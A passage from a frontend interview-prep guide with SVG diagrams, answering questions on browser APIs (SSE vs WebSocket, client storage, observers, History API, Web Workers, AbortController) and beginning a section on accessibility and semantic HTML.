  <text x="241" y="84.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">ask again</text>
  <text x="14" y="142" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">SSE</text>
  <rect x="96" y="106" width="62" height="62" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="127.0" y="141.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">client</text>
  <rect x="324" y="106" width="62" height="62" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="355.0" y="141.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">server</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="158.0,120.0 317.0,120.0"/>
  <path d="M324.0,120.0L317.0,124.0L317.0,116.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="241" y="116.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">open once</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="324.0,140.0 165.0,140.0"/>
  <path d="M158.0,140.0L165.0,136.0L165.0,144.0Z" fill="var(--accent)"/>
  <text x="241" y="136.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">event</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="324.0,160.0 165.0,160.0"/>
  <path d="M158.0,160.0L165.0,156.0L165.0,164.0Z" fill="var(--accent)"/>
  <text x="241" y="156.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">event</text>
  <text x="14" y="214" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">WebSocket</text>
  <rect x="96" y="178" width="62" height="62" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="127.0" y="213.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">client</text>
  <rect x="324" y="178" width="62" height="62" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="355.0" y="213.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">server</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="158.0,192.0 317.0,192.0"/>
  <path d="M324.0,192.0L317.0,196.0L317.0,188.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="241" y="188.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">message</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="324.0,212.0 165.0,212.0"/>
  <path d="M158.0,212.0L165.0,208.0L165.0,216.0Z" fill="var(--accent)"/>
  <text x="241" y="208.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">message</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="158.0,232.0 317.0,232.0"/>
  <path d="M324.0,232.0L317.0,236.0L317.0,228.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="241" y="228.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">message</text>
  <text x="200" y="260" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Data only flows down? SSE is the simpler choice.</text>
</svg>
```

| | Polling | SSE | WebSocket |
|---|---|---|---|
| Direction | Client pulls | Server → client (one-way) | Bidirectional (full-duplex) |
| Transport | Repeated HTTP | One long-lived HTTP | Upgraded TCP |
| Reconnect | Manual | **Automatic** (built in) | Manual (you write it) |
| Data | Any | Text only | Text + binary |
| Complexity | Lowest | Low | Higher (stateful server) |

- **Polling** (`fetch` on an interval): simplest, fine for data that changes slowly and where a few seconds of staleness is OK (a dashboard refreshing every 30s). Long-polling is a variant that holds the request open.
- **SSE**: the right default for **server→client only** streams — live scores, notifications, a progress feed, log tailing. It rides plain HTTP/2, auto-reconnects, and is trivial: `new EventSource('/api/stream')`.
- **WebSocket**: when you need **two-way, low-latency** communication — chat, collaborative editing, multiplayer, live trading. It's a persistent connection, which means stateful servers, scaling considerations, and you handle reconnection yourself.

The senior answer: don't default to WebSockets. If data only flows *down*, SSE is simpler and more robust. Reach for WebSockets when the client also needs to push frequently and latency matters.

### Q4. Compare the client-side storage options and when to use each.

| | Cookies | localStorage | sessionStorage | IndexedDB | Cache API |
|---|---|---|---|---|---|
| Capacity | ~4KB | ~5–10MB | ~5–10MB | Large (GBs) | Large |
| API | string | sync, string | sync, string | **async**, structured | async, Request/Response |
| Lifetime | Expiry/session | Persistent | Per-tab | Persistent | Persistent |
| Sent to server | **Every request** | No | No | No | No |
| Use for | Auth/session id | Small prefs, tokens | Per-tab draft | Large structured data | HTTP responses (SW) |

- **Cookies** — the only storage **automatically sent to the server**; use for session ids / auth. Small and comes with `HttpOnly`/`SameSite` security flags (see the Cookies topic).
- **localStorage** — synchronous, string-only, ~5MB, same-origin, persistent. Good for a theme or a feature flag; **bad** for large data (it blocks the main thread) or anything sensitive (XSS-readable).
- **sessionStorage** — same as localStorage but scoped to the tab and cleared when it closes.
- **IndexedDB** — asynchronous, transactional, large-capacity, stores structured objects (not just strings). The right choice for **lots of data**: offline records, cached API data, a mutation queue.
- **Cache API** — stores `Request`/`Response` pairs, used by Service Workers for offline asset/data caching.

Rule of thumb: session id → cookie; small pref → localStorage; big structured/offline data → IndexedDB; cached network responses → Cache API.

### Q5. Why is IndexedDB async while localStorage is sync, and when does it matter?

`localStorage` is **synchronous**: `localStorage.getItem('x')` blocks the main thread until it returns. That's fine for a tiny read, but reading/writing a lot of data — or doing it in a hot path — **stalls rendering and input**, causing jank. It's also string-only, so you `JSON.stringify`/`parse`, which adds CPU on the main thread.

**IndexedDB is asynchronous** by design: operations return via events/promises without blocking, and it stores **structured objects** directly (including Blobs, ArrayBuffers) in a transactional database. That's what lets it hold gigabytes and serve an offline app without freezing the UI.

```javascript
// localStorage — blocks the main thread
const prefs = JSON.parse(localStorage.getItem('prefs'));   // sync

// IndexedDB — non-blocking, structured
const db = await openDB('app');
const user = await db.get('users', userId);                // async, no jank
```

It matters the moment your data is **large or frequently accessed**. Storing a 3MB cache in localStorage will visibly hitch the page; the same in IndexedDB won't. The tradeoff is IndexedDB's clunky native API (which is why wrappers like `idb` exist) — but the async, structured, large-capacity design is exactly right for serious client-side storage.

### Q6. What does IntersectionObserver do, and why is it better than a scroll listener?

`IntersectionObserver` asynchronously notifies you when a target element **enters or leaves the viewport** (or an ancestor scroll container), without you polling scroll position.

```javascript
const io = new IntersectionObserver(entries => {
  entries.forEach(entry => {
    if (entry.isIntersecting) loadImage(entry.target);  // it's visible now
  });
});
document.querySelectorAll('img[data-src]').forEach(img => io.observe(img));
```

Why it beats a `scroll` listener:

- **Performance** — a scroll handler fires *constantly* during scroll, and if it reads layout (`getBoundingClientRect`) it forces reflow every time → jank. IntersectionObserver leaves the checks to the browser, batched, and only runs your callback (on the main thread) when intersection actually changes.
- **Correctness** — it handles nested scroll containers, thresholds ("50% visible"), and root margins ("300px before it enters") declaratively.

Use it for **lazy-loading** images/components, **infinite scroll** (observe a sentinel at the list's end), impression tracking (did the ad get seen), and triggering animations on scroll-into-view. The old scroll-listener approach is the textbook example of layout thrashing (see the Runtime Performance topic); IntersectionObserver is the platform's fix.

### Q7. What's the difference between ResizeObserver and MutationObserver?

Different things being observed:

- **ResizeObserver** — fires when an **element's size** changes, for any reason (window resize, content change, flex/grid reflow, a sibling growing). Crucially, it watches the *element*, not just the window — so a component can respond to *its own* box size (container queries in JS, responsive charts).

```javascript
new ResizeObserver(entries => {
  for (const e of entries) chart.resize(e.contentRect.width);
}).observe(chartContainer);
```

- **MutationObserver** — fires when the **DOM tree** changes: nodes added/removed, attributes changed, text edited. Used to react to DOM you don't control (a third-party widget injecting markup), to detect when an element appears, or to sync something to DOM edits.

```javascript
new MutationObserver(mutations => { /* nodes added/removed */ })
  .observe(container, { childList: true, subtree: true, attributes: true });
```

Both replaced worse patterns: ResizeObserver replaces `window.resize` + manual measurement (which missed element-only resizes and thrashed layout), and MutationObserver replaced the deprecated, synchronous, catastrophically slow Mutation *Events*. Both deliver changes **asynchronously in batches**, which is what keeps them cheap. Rule of thumb: size → ResizeObserver, structure → MutationObserver, visibility → IntersectionObserver.

### Q8. How does client-side routing change the URL without a full page reload?

Via the **History API** — `pushState` and `replaceState` change the URL bar and add a history entry **without triggering a navigation/reload**, and `popstate` fires when the user hits back/forward.

```javascript
// Navigate without reloading
history.pushState({ page: 'about' }, '', '/about');
renderRoute('/about');                       // you render the new view yourself

// Handle back/forward
window.addEventListener('popstate', e => {
  renderRoute(location.pathname);            // re-render for the URL we landed on
});
```

The flow in an SPA router: intercept link clicks (`preventDefault`), call `pushState` to update the URL, and render the matching component — no server round-trip. On back/forward, `popstate` tells you the URL changed so you render the right view. `replaceState` is for updates that *shouldn't* add a history entry (e.g. syncing a filter into the query string).

Two things to get right: the **server must fall back to `index.html`** for any deep path (`/about` typed directly must serve the app, or you get a 404 — this is the SPA rewrite rule), and you must **manage focus and scroll** on route change for accessibility (see the Accessibility topic). The newer **Navigation API** improves on all this, but `pushState`/`popstate` is the foundation every SPA router is built on.

### Q9. What are Web Components, and what problem does shadow DOM solve?

**Web Components** are the browser-native way to build reusable, framework-agnostic components, made of two main pieces:

- **Custom elements** — define your own HTML tags with behaviour: `class MyCard extends HTMLElement { connectedCallback() {...} }` then `customElements.define('my-card', MyCard)`, used as `<my-card>`.
- **Shadow DOM** — an **encapsulated** DOM subtree attached to an element, with its **styles scoped inside**. CSS in the shadow tree doesn't leak out, and page CSS doesn't leak in.

```javascript
class MyCard extends HTMLElement {
  constructor() {
    super();
    const shadow = this.attachShadow({ mode: 'open' });
    shadow.innerHTML = `<style>p { color: blue }</style><p><slot></slot></p>`;
  }
}
customElements.define('my-card', MyCard);
```

The problem shadow DOM solves is **style and DOM encapsulation** — the same problem CSS-in-JS, CSS Modules, and BEM naming try to solve with conventions. With shadow DOM the browser *enforces* it: a component's internal `<p>` styling can't be clobbered by global CSS, and its internals are hidden from `document.querySelector`. `<slot>` lets consumers project content in. Web Components' appeal is **framework independence** — a `<my-card>` works in React, Vue, or plain HTML — which is why design systems ship them; the tradeoffs are clunkier ergonomics and SSR/hydration friction compared to framework components.

### Q10. How would you offload a 500ms JSON parse that's freezing the UI?

A 500ms synchronous parse is a **long task** that blocks the main thread — no rendering, no input response, frozen scroll for half a second. Move it off the main thread.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 252" role="img" aria-label="Without a worker the parse blocks the main thread, with a worker the main thread stays free" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Moving a 500ms parse off the main thread</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Before: one thread</text>
  <text x="14" y="71" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">main</text>
  <rect x="64" y="52" width="246" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="187.0" y="71.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">JSON.parse: UI frozen</text>
  <rect x="314" y="52" width="72" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="350.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">render</text>
  <text x="14" y="118" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">After: a Web Worker</text>
  <text x="14" y="147" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">main</text>
  <rect x="64" y="128" width="246" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="187.0" y="147.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">free: input, scroll, paint</text>
  <rect x="314" y="128" width="72" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="350.0" y="147.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">render</text>
  <text x="14" y="215" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">worker</text>
  <rect x="92" y="196" width="218" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="201.0" y="215.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">JSON.parse</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="78.0,158.0 78.0,211.0 85.0,211.0"/>
  <path d="M92.0,211.0L85.0,215.0L85.0,207.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="86" y="182" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">postMessage(text)</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="310.0,211.0 350.0,211.0 350.0,165.0"/>
  <path d="M350.0,158.0L354.0,165.0L346.0,165.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="342" y="182" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">result</text>
  <text x="200" y="244" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The payload is copied each way, so very large ones cost time.</text>
</svg>
```

**Web Worker** is the right tool:

```javascript
// main thread stays free
const worker = new Worker('parser.js');
worker.postMessage(rawText);
worker.onmessage = e => updateUI(e.data);   // main thread only does the cheap DOM part

// parser.js
onmessage = e => postMessage(JSON.parse(e.data));   // heavy parse off-thread
```

Caveats and alternatives:

- The data crosses the boundary by **structured clone**, so very large payloads pay a serialization cost — sometimes enough to erode the win. Measure. Transferring an ArrayBuffer (zero-copy transfer) helps for binary.
- If you can't use a worker, **chunk the work** and yield to the event loop between chunks (`await scheduler.yield()` or `setTimeout(0)` between batches) so the browser can paint and handle input between slices — this keeps the page responsive even though total time is unchanged.
- Best of all: **don't parse 500ms of JSON on the client** — paginate the API, stream it, or move the transform to the server.

The principle (from the Event Loop / Runtime Performance topics): never run a long synchronous task on the main thread; offload it or break it up.

### Q11. What is `structuredClone` and why does it matter for `postMessage`?

`structuredClone(value)` deep-copies a value using the **structured clone algorithm** — and unlike `JSON.parse(JSON.stringify(x))`, it correctly handles `Map`, `Set`, `Date`, `RegExp`, `ArrayBuffer`, typed arrays, and **circular references**, none of which survive a JSON round-trip.

```javascript
const original = { when: new Date(), tags: new Set(['a']), self: null };
original.self = original;                  // circular
const copy = structuredClone(original);    // works — JSON would throw / lose types
```

It matters for `postMessage` because that's the *same algorithm* the browser uses to move data across boundaries — worker ↔ page, tab ↔ tab (`BroadcastChannel`), `window.postMessage`. Understanding this explains the key constraint: data passed to a worker is **copied, not shared**, so:

- Mutating the object on one side doesn't affect the other.
- Functions and DOM nodes **can't** be cloned (you'll get a `DataCloneError`). Class instances clone as plain objects, losing their prototype and methods.
- Large objects cost real time to clone on both sides, which is the hidden tax of worker communication.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 244" role="img" aria-label="Cloning leaves both sides with a copy, transferring moves the buffer to the worker" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">postMessage: clone or transfer</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Default: structured clone</text>
  <rect x="14" y="52" width="130" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="79.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">page: data</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="144.0,69.0 249.0,69.0"/>
  <path d="M256.0,69.0L249.0,73.0L249.0,65.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="62" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">copy</text>
  <rect x="256" y="52" width="130" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="321.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">worker: data</text>
  <text x="200" y="104" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Two separate objects. Large ones take time to copy.</text>
  <text x="14" y="140" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Transfer: postMessage(buf, [buf])</text>
  <rect x="14" y="150" width="130" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="79.0" y="171.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">page: lost it</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="144.0,167.0 249.0,167.0"/>
  <path d="M256.0,167.0L249.0,171.0L249.0,163.0Z" fill="var(--accent)"/>
  <text x="200" y="160" text-anchor="middle" font-size="11.5" fill="var(--accent)">move</text>
  <rect x="256" y="150" width="130" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="321.0" y="171.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">worker: buf</text>
  <text x="200" y="202" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Ownership moves with zero copy.</text>
  <text x="200" y="234" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Only transferables, such as an ArrayBuffer, can move.</text>
</svg>
```

The escape hatch is **transferables**: `worker.postMessage(buf, [buf])` *transfers* an ArrayBuffer's ownership (zero-copy) instead of cloning it — fast, but the sender loses access. `structuredClone` as a standalone function is also just a handy way to deep-copy state without a library.

### Q12. How would you sync state across multiple open tabs of your app?

Several same-origin mechanisms, best-to-worst for most cases:

- **`BroadcastChannel`** — a purpose-built pub/sub channel between same-origin tabs/workers. Cleanest.

```javascript
const bus = new BroadcastChannel('app');
bus.postMessage({ type: 'logout' });       // other tabs receive this
bus.onmessage = e => { if (e.data.type === 'logout') redirectToLogin(); };
```

- **`storage` event** — writing to `localStorage` fires a `storage` event **in other tabs** (not the writer). The classic pre-BroadcastChannel trick; still useful because it doubles as persistence.

```javascript
window.addEventListener('storage', e => {
  if (e.key === 'auth' && !e.newValue) redirectToLogin();  // logged out elsewhere
});
```

- **Shared Worker** — one worker instance shared by all tabs, acting as a coordination hub (a single WebSocket shared across tabs).
- **Service Worker** — can broadcast to all controlled clients.

The canonical use cases: propagate **logout/login** to every tab, sync a **theme** change, keep a cart consistent, or elect one tab to own a WebSocket. `BroadcastChannel` is the modern default; the `storage` event is the widely-supported fallback that also persists the value. Remember the data crosses via structured clone, so pass plain serializable messages.

### Q13. `fetch` vs `XMLHttpRequest` — what's the difference and when would you still use XHR?

`fetch` is the modern promise-based networking API; `XMLHttpRequest` (XHR) is the older event-based one. `fetch` is cleaner, streams responses, integrates with `AbortController`, Service Workers, and async/await.

```javascript
const res = await fetch('/api/data', { signal: ctrl.signal });
if (!res.ok) throw new Error(res.status);   // note: fetch does NOT reject on 4xx/5xx
const data = await res.json();
```

Two `fetch` gotchas to name in an interview: it **only rejects on network failure**, not on HTTP error status — a 404 or 500 is a *resolved* response with `res.ok === false`, so you must check `res.ok` yourself; and by default it **doesn't send cookies cross-origin** unless you set `credentials: 'include'`.

You'd still reach for **XHR** in a few cases: **upload progress events** (`fetch` request bodies historically couldn't report upload progress; XHR's `upload.onprogress` can), synchronous requests in legacy code (don't), and older-browser support without a polyfill. For everything else, `fetch` wins — and pairing it with `AbortController` (cancellation) and proper `res.ok` checks is the expected baseline. Newer streaming/`Request` APIs are closing the last XHR gaps.

### Q14. How do you implement infinite scroll correctly with browser APIs?

Use an **IntersectionObserver on a sentinel** element at the end of the list — when it scrolls into view, fetch the next page.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 270" role="img" aria-label="The sentinel below the viewport enters the 300px root margin and triggers the next fetch" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Infinite scroll with a sentinel</text>
  <rect x="30" y="32" width="170" height="112" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="40" y="42" width="150" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="115.0" y="59.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">row</text>
  <rect x="40" y="75" width="150" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="115.0" y="92.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">row</text>
  <rect x="40" y="108" width="150" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="115.0" y="125.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">row</text>
  <text x="212" y="84" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">viewport</text>
  <rect x="30" y="148" width="170" height="78" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="156" width="150" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="115.0" y="173.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">row</text>
  <rect x="40" y="190" width="150" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="115.0" y="207.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sentinel</text>
  <text x="212" y="164" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">rootMargin: 300px</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="200.0,203.0 233.0,203.0"/>
  <path d="M240.0,203.0L233.0,207.0L233.0,199.0Z" fill="var(--accent)"/>
  <text x="246" y="200" text-anchor="start" font-size="11.5" fill="var(--accent)">inside the margin:</text>
  <text x="246" y="216" text-anchor="start" font-size="11.5" fill="var(--accent)">fetch next page</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The fetch starts before the user reaches the end.</text>
  <text x="200" y="262" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">New rows push the sentinel down again.</text>
</svg>
```

```javascript
const sentinel = document.querySelector('#load-more');
const io = new IntersectionObserver(async ([entry]) => {
  if (!entry.isIntersecting || loading) return;
  loading = true;
  const next = await fetchPage(cursor);     // cursor pagination, not offset
  appendRows(next.items);
  cursor = next.nextCursor;
  if (!next.nextCursor) io.disconnect();    // no more pages
  loading = false;
}, { rootMargin: '300px' });                // prefetch before it's fully visible
io.observe(sentinel);
```

The pieces that make it *correct*:

- **IntersectionObserver, not a scroll listener** — no handler on every scroll event, no layout thrash.
- **`rootMargin`** to fetch *ahead* of the viewport so content is ready before the user reaches it.
- **A loading guard** so a fast scroll doesn't fire duplicate fetches.
- **Cursor pagination** so inserts/deletes don't duplicate or skip rows (see the Data Fetching topic).
- **List virtualization** for very long lists so the DOM doesn't grow unbounded and tank memory/scroll perf.

And the accessibility caveat (from the Accessibility topic): infinite scroll hides the footer, breaks the back button, and disorients screen-reader users — provide a "Load more" button fallback and manage focus, or prefer paginated navigation when users need to *find* things.

### Q15. What is the `AbortController`, and how is it used beyond `fetch`?

`AbortController` is a general-purpose **cancellation signal** primitive. You create one, pass its `.signal` to something that supports it, and call `.abort()` to cancel.

Beyond `fetch`, its most useful trick is **auto-removing event listeners**: pass the signal as a listener option and one `abort()` tears down *all* of them at once — perfect for component cleanup.

```javascript
const ctrl = new AbortController();
const { signal } = ctrl;

fetch('/api/data', { signal });
window.addEventListener('resize', onResize, { signal });
el.addEventListener('click', onClick, { signal });

ctrl.abort();   // cancels the fetch AND removes both listeners in one call
```

It's also consumed by other modern APIs (some observers, `addEventListener`, streams), and you can build your own abortable async functions by checking `signal.aborted` and listening for the `abort` event. This makes it the standard **teardown mechanism** for the imperative parts of a component: one controller owns every subscription the component made, and unmount is a single `abort()`. That pattern eliminates the classic memory leak of forgotten listeners (see the Runtime Performance topic on detached-node/listener leaks). `AbortSignal.timeout(ms)` even gives you a fetch timeout for free.

### Q16. A third-party widget injects DOM into your page and you need to react to it. Which API?

**MutationObserver** — it fires when the DOM tree changes, which is exactly the case where content appears that *you didn't render* and can't hook into directly.

```javascript
const observer = new MutationObserver(mutations => {
  for (const m of mutations) {
    for (const node of m.addedNodes) {
      if (node.matches?.('.widget-injected')) enhance(node);   // react to it
    }
  }
});
observer.observe(document.body, { childList: true, subtree: true });
```

Why MutationObserver and not the alternatives: you can't add a `load` handler to markup a third party injects at an unknown time, polling with `setInterval` to check "is it there yet" wastes CPU and adds latency, and the old **Mutation Events** were deprecated for being synchronous and ruinously slow (they fired on every single DOM change, blocking the mutation). MutationObserver delivers changes **asynchronously in batches**, so it's cheap even on a busy DOM.

Scope it tightly to avoid overhead: observe the narrowest container you can rather than all of `document.body`, and use the config flags (`childList`, `subtree`, `attributes`, `attributeFilter`) to watch only what you care about. Disconnect (`observer.disconnect()`) once you've found what you needed, or on cleanup, so it doesn't run forever. This is the standard technique for integrating with ads, chat widgets, A/B-test tools, or any script that mutates the page outside your control.

## Accessibility & Semantics

### Summary

**What this topic covers**

Accessibility (a11y) is an **engineering correctness** concern, not a visual-design one — and that's the angle here. When you use the right HTML element, the browser gives you keyboard support, focus behaviour, and screen-reader semantics **for free**; when you build a button out of a `<div>`, you have to re-implement all of that by hand, and you'll get it wrong. The topic covers: **semantic HTML first** (native elements and the behaviour they carry); the **accessibility tree** (the parallel tree assistive tech actually reads); **ARIA** roles/states/properties and the golden rule "no ARIA is better than bad ARIA"; **keyboard navigation and focus management** (tab order, `tabindex`, focus traps, skip links, roving focus); **accessible names** (labels, `alt`, `aria-label`); **live regions** for announcing dynamic changes; **forms and error announcement**; why a11y overlaps with **SEO and general correctness**; and **how to test it** (axe, keyboard-only, a screen reader). The 16 questions run from "why semantic HTML" to "make this custom `<div>` dropdown accessible."

**Mental model**

The browser maintains an **accessibility tree** in parallel with the DOM — a stripped-down tree of *roles, names, states, and values* that it exposes to assistive technology (screen readers, voice control, switch devices) via the OS accessibility APIs. Your job is to make that tree correct. Native semantic HTML populates it correctly **automatically**: a `<button>` shows up as `{role: button, name: "Save", focusable, clickable}`. A `<div onclick>` shows up as *nothing useful* — a screen reader user can't find it, can't focus it, and doesn't know it's interactive. So the mental model is: **choose the element for the semantics you need, and only reach for ARIA to fill genuine gaps.** ARIA doesn't add behaviour — `role="button"` on a div makes a screen reader *announce* "button" but does not make it focusable or keyboard-operable; you still have to add `tabindex`, and `keydown` handlers for Enter/Space. Every ARIA attribute is a promise you now have to keep in JavaScript.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 318" role="img" aria-label="A native button gives role, name, focus and keys; a div with onclick gives nothing; a div with a role gives a role and name but no behaviour" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">What assistive tech is told</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="76" y="50" text-anchor="middle">You write</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="282" y="50" text-anchor="middle">Accessibility tree and keyboard</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="60" width="130" height="62" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="87.6" text-anchor="middle">&lt;button&gt;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="102.6" text-anchor="middle">Save</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="140,91 164,91"/>
  <path fill="currentColor" fill-opacity=".8" d="M172,91L164,95.5L164,86.5Z"/>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="174" y="60" width="216" height="62" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="80.1" text-anchor="middle">role: button, name: Save</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="95.1" text-anchor="middle">focus: yes</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="110.1" text-anchor="middle">Enter and Space: yes</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="134" width="130" height="62" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="161.6" text-anchor="middle">&lt;div onclick&gt;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="176.6" text-anchor="middle">Save</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="140,165 164,165"/>
  <path fill="currentColor" fill-opacity=".8" d="M172,165L164,169.5L164,160.5Z"/>
